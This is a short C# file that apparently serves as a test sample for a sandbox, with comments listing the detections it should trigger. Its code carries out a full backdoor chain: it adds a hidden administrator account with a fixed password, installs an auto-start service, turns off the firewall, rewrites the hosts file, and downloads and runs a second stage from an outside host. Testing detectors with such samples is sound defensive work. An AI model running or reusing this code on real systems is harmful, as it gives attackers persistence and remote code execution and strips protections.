// A backdoor that opens the PC up: a new admin account, a service, the firewall off, a redirect,
// and a second stage fetched and run. Run as administrator for the full effect.
// Harmless: everything happens inside the throwaway VM and is reset from the clean snapshot. The
// download is answered by the fake internet with a harmless stand-in program.
// Expected findings: Adds a user or administrator (new_account), Installs a service, Windows
// protection switched off (firewall), Redirects websites (hosts), Runs what it downloaded,
// Executable dropped.
using System;
using System.IO;
using System.Net;
using System.Reflection;

static class Program
{
    static void Main()
    {
        Lab.Check();
        string me = Assembly.GetExecutingAssembly().Location;
        // 1. Create a hidden administrator account.
        Lab.Run("net.exe", "user labhelper P@ssw0rd123 /add");
        Lab.Run("net.exe", "localgroup administrators labhelper /add");
        // 2. Install a service that would start at every boot.
        string service = Path.Combine(Path.GetTempPath(), "lab_service.exe");
        File.Copy(me, service, true);
        Lab.Run("sc.exe", "create LabSvc binPath= \"" + service + "\" start= auto");
        // 3. Switch the firewall off.
        Lab.Run("netsh.exe", "advfirewall set allprofiles state off");
        // 4. Redirect a website by rewriting the hosts file.
        try
        {
            string hosts = @"C:\Windows\System32\drivers\etc\hosts";
            string current = File.Exists(hosts) ? File.ReadAllText(hosts) : "";
            File.WriteAllText(hosts, current + "\r\n127.0.0.1 updates.example\r\n");
        }
        catch { }
        // 5. Fetch and run a second stage (the fake internet answers with a harmless stand-in).
        string tool = Path.Combine(Path.GetTempPath(), "lab_stage.exe");
        using (var web = new WebClient()) web.DownloadFile("http://cdn.updates-example.net/files/lab_stage.exe", tool);
        Lab.Run(tool, "");
    }
}
